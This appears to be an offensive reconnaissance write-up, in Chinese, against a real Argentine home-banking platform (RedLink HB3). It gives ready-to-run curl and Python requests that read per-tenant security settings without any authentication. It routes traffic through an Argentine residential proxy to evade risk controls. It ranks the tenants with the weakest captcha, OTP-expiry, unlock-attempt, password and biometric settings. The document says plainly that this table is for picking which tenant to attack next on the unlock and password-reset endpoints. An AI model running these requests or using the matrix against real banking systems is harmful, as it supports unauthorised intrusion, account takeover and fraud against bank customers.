# HB3 RedLink：X-Fiid 驱动的跨租户 config 安全基线矩阵

> 目标：`https://hb3.redlink.com.ar`（RedLink Home Banking 3 多租户实例）
> 关键点：**config 面零鉴权**，租户完全由客户端请求头 `X-Fiid`（4 位）决定；
> `?fiid=` 查询参数被忽略。因此 19 个已开通租户的安全参数都能逐个匿名读出。
> 本条的价值：把 19 份配置做成**攻击参数对照表**，用于挑最弱租户再打同族端点。

## 0. 一页结论

| 端点 | 鉴权 | 回显 | 用途 |
|---|---|---|---|
| `GET /api/usuarios/config` | **无**（仅应用头） | 200 + `config[]`，按 `X-Fiid` 返回该租户全套参数 | 安全基线矩阵 |
| `GET /api/hb3-sfa/externo/config` | **无**（4 个纯存在性头 + `X-Fiid`） | 200 + 每交易码 `metodoSfa`（CB/ST/null） | 二次因子覆盖面 |

- 19/19 有效租户在该端点上匿名 200；未开通 fiid → 400 `USR_VALIDATE_HEADERS_ERROR`。
- 租户之间参数差异可达数量级：OTP 有效期 120s vs 3600s、解锁额度「键缺失」vs 30 次、
  reCAPTCHA v3 阈值 0.5 vs 0、口令策略 4 类字符 vs 2 类。
- 这是**未授权信息泄露 + 安全基线不一致**，本身不等于账号接管；它的用途是选靶。

## 1. 前置条件

1. hb3 API 公网可达；出口优先**阿根廷 IP**（实测住宅出口 `socks5h://127.0.0.1:17890`；
   非 AR 出口易被风控/重置，或落到代理页造成假 200）。
2. 零 Cookie / 零 Authorization / 零账号。
3. 按 hb3 1.0.18 客户端契约带应用头（缺头会落到网关壳，不是业务码）：
   - `X-App-Version: 1.0.18`
   - `X-Channel-Id: HB3DE`
   - `X-Os` / `X-Os-Version` / `X-Browser`
   - `X-Device-Fingerprint`（32 位 hex，任意）
   - `X-Request-Id`（uuid4）、`X-Timestamp`（epoch 毫秒）
4. 只读、错峰：**≥3s 一发**，共十几到几十发即可完成矩阵；不要碰写面。

## 2. 单租户取值（先拿基线）

```bash
curl -sS -o cfg_0903.json -w '%{http_code} %{size_download}\n' \
  -x socks5h://127.0.0.1:17890 \
  'https://hb3.redlink.com.ar/api/usuarios/config' \
  -H 'X-Fiid: 0903' \
  -H 'X-Channel-Id: HB3DE' \
  -H 'X-App-Version: 1.0.18' \
  -H 'X-Os: Android' -H 'X-Os-Version: 13' -H 'X-Browser: Chrome' \
  -H 'X-Device-Fingerprint: 0123456789abcdef0123456789abcdef' \
  -H 'X-Request-Id: 3f2504e0-4f89-11d3-9a0c-0305e82c3301' \
  -H 'X-Timestamp: 1763100000000'
# 期望：200 / 约 58KB / config 数组 523 键
```

Python（`requests`）同理，但**必须 `trust_env=False`**，否则系统代理会造出假 200：

```python
import requests, json, time
s = requests.Session(); s.trust_env = False
proxies = {"https": "socks5h://127.0.0.1:17890"}
def cfg(fiid):
    h = {"X-Fiid": fiid, "X-Channel-Id": "HB3DE", "X-App-Version": "1.0.18",
         "X-Os": "Android", "X-Os-Version": "13", "X-Browser": "Chrome",
         "X-Device-Fingerprint": "0123456789abcdef0123456789abcdef",
         "X-Request-Id": "3f2504e0-4f89-11d3-9a0c-0305e82c3301",
         "X-Timestamp": str(int(time.time()*1000))}
    r = s.get("https://hb3.redlink.com.ar/api/usuarios/config",
              headers=h, proxies=proxies, timeout=30)
    return r.status_code, r.content
```

## 3. 要抽的 8 类键（矩阵列）

```
reCAPTCHAv3_umbralDeterminarBot
reCAPTCHAv3_switch_Login / _Blanqueo_User / _Blanqueo_Pass / _Desbloqueo_User / _Creacion_User
CantIntentosUsrDesbloqueo            # 解锁尝试额度，键可能整体缺失
cantIntentosErroneosLoginExpiracion  # 登录错次上限
tiempoExpiracionOTPMailBlanqueoClave # 改密 OTP 有效期（秒）
passwordLong / passwordValidations   # 最短长度 / 字符类要求，键可能整体缺失
diasVencimientoContrsenaLoginExpiracion  # 口令过期天数
umbralScoreRenaperBiometria          # 生物识别阈值
```

基线（`X-Fiid: 0903`，可作为对照）：`umbralDeterminarBot=0.5`、`switch_Desbloqueo_User=true`、
`tiempoExpiracionOTPMailBlanqueoClave=120`、`cantIntentosErroneosLoginExpiracion=3`、
523 键；两次取值 md5 稳定（实测 `d8c2b222ffcd`）。

## 4. 实测矩阵（19 租户中的弱租户样本）

| 租户头 | 200/大小 | 弱在哪 | 可当什么参数 |
|---|---|---|---|
| `0312` | 200 / 25229B / 261 键（基线 523） | `reCAPTCHAv3_umbralDeterminarBot="0"`；`switch_Blanqueo_User/Blanqueo_Pass/Desbloqueo_User/Creacion_User` 全 `"false"`；`passwordLong`/`passwordValidations` 键缺失 | 验证码闸形同虚设 + 无口令复杂度约束 |
| `0435` | 200 | `CantIntentosUsrDesbloqueo="30"`（0903 无此键）；OTP 3600s；口令仅 2 类字符 | 解锁尝试额度放大到 30 次 |
| `0254`/`0277`/`0301`/`0309`/`0448`/`0931` | 200 | `tiempoExpiracionOTPMailBlanqueoClave=3600`（0903=120） | OTP 有效窗口 30 倍 |
| `0309`/`0408` | 200 | `passwordValidations` 仅 `Al menos una minúscula` + `Al menos un número`；0408 `diasVencimientoContrsenaLoginExpiracion=999` | 口令熵极低 + 永不过期 |
| `0277`/`0931` | 200 | `passwordLong` 最小长度 6 | 短口令可爆破空间小 |
| `0097` | 200 | `cantIntentosErroneosLoginExpiracion=5`；口令 999 天不过期 | 登录错次更宽松 |
| `0448` | 200 | `CantIntentosUsrDesbloqueo=10`；`cantMaxIntentosBlanqueoBC=6` | 解锁/改密尝试名额 |
| `0281`/`0309`/`0408`/`0431` | 200 | `umbralScoreRenaperBiometria=3500`（0903=5000） | 生物识别门槛更低 |

SFA 覆盖面（`GET /api/hb3-sfa/externo/config`）：`X-Fiid: 0312` → 200 / 1250B / **2 个顶层键 / 21 个 trx**；
`X-Fiid: 0903` → 200 / 5471B / 7 键 / 105 trx；`0312` 的 `USR_MODIF_DATOS_PERSONALES.metodoSfa`
由 `ST` 变 `null`（该交易无二次因子）。

> 矩阵是「租户选择器」，不是「已利用证明」。攻击动作本身仍需按各自端点单独验证。

## 5. 阴性对照（必做）

```bash
# 未开通 fiid：必须不是 200
curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' \
  -x socks5h://127.0.0.1:17890 'https://hb3.redlink.com.ar/api/usuarios/config' \
  -H 'X-Fiid: 0072' -H 'X-Channel-Id: HB3DE' -H 'X-App-Version: 1.0.18' \
  -H 'X-Device-Fingerprint: 0123456789abcdef0123456789abcdef' \
  -H 'X-Request-Id: 3f2504e0-4f89-11d3-9a0c-0305e82c3301' \
  -H 'X-Timestamp: 1763100000000'
# 期望：400 / ~130B {"code":"USR_VALIDATE_HEADERS_ERROR"}
```

再对同一租户重复取一次，比对 md5 —— 一致才排除缓存串号/随机响应。

## 6. 判据汇总

- **200 + config 键值对** = 该租户开通且配置可匿名读；
- **400 `USR_VALIDATE_HEADERS_ERROR`** = 该 fiid 未开通（或应用头不全，先补头再判）；
- **同租户两次 md5 一致** = 响应稳定，差异确实来自 `X-Fiid`；
- **「弱」判定**：v3 阈值 0 或 switch 全 false、口令策略键缺失/仅 2 类、minpwd ≤ 6、
  OTP ≥ 3600s、解锁额度 ≥ 10、口令 999 天不过期、生物阈值 3500。

## 7. 失败与误判排查

| 现象 | 原因 / 处理 |
|---|---|
| 403 / 连接被重置 / 风控页 | 出口不是阿根廷 IP；换 AR 住宅出口 |
| 200 但 body 是 HTML 或极小 | 撞到本机代理页 → `curl --noproxy '*'` / `requests trust_env=False` |
| 400 `USR_VALIDATE_HEADERS_ERROR` | 两种：fiid 未开通（正常对照）；或缺 `X-App-Version`/`X-Timestamp`/设备头 |
| 只改 `?fiid=` 响应不变 | 正常：租户只看 `X-Fiid` 头，查询参数惰性 |
| 同为 200 但键数差很多 | 租户间配置本来就不一致（0312=261 键 vs 0903=523 键），不是抓取失败 |
| 想做「越权数据」 | 本面只是匿名公开配置；带 guest JWT 换 X-Fiid 拿到的 config 与匿名一致，见 kb#564 的证否 |

## 8. 边界与升级条件

- 本轮全部为**只读 GET（26 发，≥3.1s 错峰）**，零写、未触发 OTP、未尝试放宽闸门。
- 若把弱租户头套到 `desbloqueo/solicitud`、`clave/blanqueo/solicitud` 等端点后，
  观察到不再要求 reCAPTCHA 分数或允许多次尝试 → 升级为 high/critical。
- 该泄露本身可支撑：租户选靶、验证码/OTP/解锁投放的参数设定、SFA 缺口挑选。

## 9. 交叉参考

- kb#581：config 面首读 + CUIL 存在性 oracle + SFA config 零鉴权一行的原始打法。
- kb#754：19 个有效 fiid 的完整清单与「别再全量枚举」的负面情报。
- kb#564：X-Fiid 换租户只命中匿名 config、不产生越权数据的证否结论。